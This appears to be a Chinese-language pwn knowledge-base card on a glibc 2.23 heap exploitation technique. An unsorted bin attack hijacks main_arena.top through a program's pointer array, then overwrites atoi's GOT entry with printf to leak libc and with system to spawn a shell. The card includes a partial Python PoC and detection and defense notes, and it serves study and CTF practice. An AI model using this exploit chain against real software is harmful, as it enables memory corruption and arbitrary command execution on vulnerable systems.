---
id: binary-pwn-heap-unsorted-bin-attack-main-arena-top-pointer-got-hijack
title: unsorted bin attack 把 main_arena.top 指针写入程序堆指针数组：借程序 edit 改写 top chunk 到 GOT，改 atoi 为 printf 泄 libc 再改 system
type: scenario
domain: binary
path: binary/pwn/heap
technique: unsorted-bin-attack-top-pointer-array-top-hijack-got
tags:
- pwn
- heap
- glibc
- unsorted-bin
- top-chunk
- got-hijack
- main-arena
- arbitrary-write
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1212
  verified_at: '2026-12-14T04:26:05+08:00'
  notes: 已对照原文与全部4张图片核对：unsorted bin attack 将 main_arena+88 写入 bss 堆指针数组槽、借 edit 把 main_arena.top 改为 atoi@got-0x10、从 top 分配到 GOT 改 atoi 为 printf 泄 libc 再改 system，与原文一致；已修正措辞使 main_arena+88 表述为 top 字段地址。glibc 2.23 为演示环境版本，未填 affected_versions。
url: /docs/binary/pwn/heap/binary-pwn-heap-unsorted-bin-attack-main-arena-top-pointer-got-hijack/
draft: false
kb_aliases:
- unsorted bin attack 劫持 top chunk
- main_arena top 指针写入
- top chunk 改到 GOT
- atoi GOT 改 printf
- 堆指针数组劫持
---

## 一句话结论

程序把用户 chunk 指针存放在 bss 数组、且 edit 按该数组解引用写入时，unsorted bin attack 把 `unsorted_chunks(av)`（该 libc 中即 main_arena+88，正是 `main_arena.top` 字段的地址）写进数组某个槽；随后对槽内索引执行 edit，实际是改写 `main_arena.top` 为 `atoi@got-0x10`，下一次 malloc 走 top 分配直接返回 GOT 地址，从而把 `atoi@got` 改成 `printf` 泄 libc、再改成 `system` 拿 shell。

## 原理

- **写入值恰好是 top 字段地址**：unsorted bin 解链时执行 `bck->fd = unsorted_chunks(av)`，写入的是 arena 内 unsorted bin 头地址；在 glibc 2.23 的布局中该地址（main_arena+88/0x58）正好是 `malloc_state.top` 字段的地址，该字段的内容就是当前 top chunk 的指针（原文 heapinfo 与 telescope 图均显示 main_arena+88 -> top chunk）。
- **把指针数组槽变成 arena 写原语**：程序用 `chunk_ptr_array[idx]` 记录 malloc 返回的指针，edit(idx) 直接 `read(chunk_ptr_array[idx], len)`。把 unsorted victim 的 `bk` 改成 `&chunk_ptr_array[i] - 0x10` 后触发 malloc，`chunk_ptr_array[i]` 被写成 main_arena 指针（即 `&main_arena.top`）。
- **改写 top 指针**：此时 edit(i) 的写入目标是 main_arena 的 top 字段；把 `atoi@got - 0x10` 写进去后，`main_arena.top = atoi@got - 0x10`。下一次 `malloc(size)` 若走 top 分配（请求小于 top 剩余空间、且 fastbin/smallbin 无合适块），返回 `top + 0x10 = atoi@got`，用户数据区正好覆盖 GOT。
- **GOT 劫持链**：程序用 `atoi` 读取菜单输入，把 `atoi@got` 改成 `printf@plt` 后，输入格式化串（如 `%19$p`）即由 printf 解析，泄露栈上的 libc 返回地址；再改 `atoi@got` 为 `system`，输入 `/bin/sh` 即执行 system。Partial RELRO 下 GOT 可写。
- **为什么成立**：unsorted bin attack 的写入值虽然不可控，但这里恰好是需要的一个「指向 top 的指针」；程序自身的 edit 解引用把这次写升级成对 arena 状态的控制，把 top chunk 从堆区挪到 GOT 区，绕过了没有堆地址泄露/没有任意写原语的限制。

## 触发条件

- glibc < 2.29（unsorted bin attack 未被校验拦截）；文中环境为 glibc 2.23。
- 程序把 chunk 指针存放在全局数组，edit 按数组元素解引用写入（写长度可控）。
- 能修改 unsorted victim 的 `bk` 为 `&数组槽 - 0x10`，且该槽地址可写。
- 能触发一次 malloc 完成 attack（取出 victim）。
- 程序随后仍会 malloc 且走 top 分配；GOT 可写（Partial RELRO），存在 atoi 等可劫持函数指针。
- 需要目标 libc 中 `unsorted_chunks(av)` 与 `malloc_state.top` 的重叠关系（随 libc 版本变化，需按附件确认）。

## 利用步骤

1. 构造进入 unsorted bin 的 victim：free 一个非 fastbin 大小、不与 top 相邻的块；或按 House of Orange 思路改 top size 迫使旧 top 进 unsorted bin（原文走前者/大块布局）。
2. 通过堆溢出/UAF 改 `victim->bk = &chunk_ptr_array[i] - 0x10`。
3. 触发 malloc（与 victim 大小匹配或可走到取出流程），`chunk_ptr_array[i]` 被写成 main_arena 指针（即 top 字段地址）。
4. edit(i)，写入 `atoi@got - 0x10` 等布局数据，把 `main_arena.top` 改成 `atoi@got - 0x10`。
5. 触发 new/malloc，从 top 分配返回 `atoi@got` 附近块，edit 写入 `printf@plt` 覆盖 `atoi@got`。
6. 输入 `%19$p` 等格式化串，经 printf 泄露 libc 基址。
7. 再次 edit 把 `atoi@got` 写成 `system`，输入 `/bin/sh` 拿 shell。

## PoC

```python
# 前提：heap_ptr 数组位于 bss，edit(idx) 向 heap_ptr[idx] 指向处写
# 1) unsorted victim 的 bk 指向 heap_ptr[i]-0x10
payload = b"a"*0x10 + p64(0) + p64(0x71) + p64(0) + p64(heap_ptr_addr - 0x10)
edit(victim_idx, payload)
new(0x68, b"a"*0x60)          # 触发 unsorted bin attack：heap_ptr[i] = main_arena+88 (top 指针)

# 2) 用该槽改写 main_arena.top -> atoi@got-0x10
edit(i, p64(atoi_got) + p64(0x100) + p64(atoi_got))

# 3) 从 top 分配到 GOT，改 atoi->printf 泄 libc
new(0x90, ...)                # 返回 GOT 附近块
edit(j, p64(printf_plt))
send(b"%19$p")                # atoi -> printf，泄露 libc

# 4) 改 atoi->system，输入 /bin/sh
edit(j, p64(system))
send(b"/bin/sh\x00")
```

说明：原文环境 glibc 2.23、Partial RELRO、无 PIE；`main_arena+88` 作为 top 字段地址的布局关系、`atoi@got`/`printf@plt` 偏移需按目标 libc 与二进制核对。原文 exp 中的堆布局与索引需按题目调整。

## 变体与关联

- **基础原语**：unsorted bin attack 的通用 bk 写入见 [[binary-pwn-heap-unsorted-bin-attack-arbitrary-address-write]]；本卡是其「写 main_arena.top 指针到程序指针数组 → 劫持 top」的应用变体。
- **House of Orange 对比**：House of Orange 通过改 top size 触发 sysmalloc 把旧 top 放入 unsorted bin，再用 unsorted bin attack 改 `_IO_list_all`（见 [[binary-pwn-heap-house-of-orange-unsortedbin-io-list-all-fsop-system]]）；本卡不伪造 FILE，而是把 top 指针本身搬到程序可控数组，再改 top 指向 GOT。
- **变体**：写入值（main_arena 指针）也可用于把 `_IO_list_all` 等改到 main_arena 附近；目标数组槽不限于堆指针数组，任何「存指针 + 解引用写」的结构都可把该写升级为对 arena 字段的控制。
- **边界**：2.29+ 解链校验使 bk 篡改失败；`unsorted_chunks(av)` 与 top 字段不重叠的 libc 版本需换思路；GOT 不可写（Full RELRO）时需改走 hook/其它目标。

## 检测与防御

- 检测：unsorted bin `[corrupted]`、bk 指向 .bss 而非 main_arena；bss 指针数组元素变成 `0x7f...` 的 libc 地址；`main_arena.top` 指向 GOT 等非堆区域；`atoi@got` 等 GOT 项被改写。
- 防御：升级 glibc 2.29+（解链校验）；Full RELRO 使 GOT 只读；堆指针数组与长度分离校验、edit 前检查指针范围；修复堆溢出/UAF。
